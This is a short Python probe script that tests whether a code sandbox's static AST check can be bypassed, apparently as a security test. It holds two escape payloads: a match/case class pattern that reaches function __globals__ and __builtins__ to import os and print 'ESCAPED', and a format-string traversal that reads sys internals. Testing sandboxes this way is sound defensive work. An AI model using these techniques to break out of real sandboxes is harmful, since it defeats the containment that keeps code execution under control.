"""Probe: does a match/case class pattern reach attributes the AST check forbids?"""

from neuroroute.tools.py_sandbox import check_code, run_python

PAYLOADS = {
    "match_globals_getcwd": """
import fractions
O = int.mro()[-1]
match fractions.Fraction.limit_denominator:
    case O(__globals__=g):
        b = g["__builtins__"]
        os = b["__import__"]("os")
        print("ESCAPED", os.getcwd(), os.getpid())
""",
    "format_traversal_read_only": """
import fractions
print("{0.limit_denominator.__globals__[sys].version}".format(fractions.Fraction))
""",
}
for name, code in PAYLOADS.items():
    try:
        check_code(code)
        chk = "passes static check"
    except Exception as e:
        chk = f"rejected: {e}"
    r = run_python(code)
    print(f"[{name}] {chk} | ok={r.ok} stdout={r.stdout[:200]!r} err={r.error[:200]!r}")
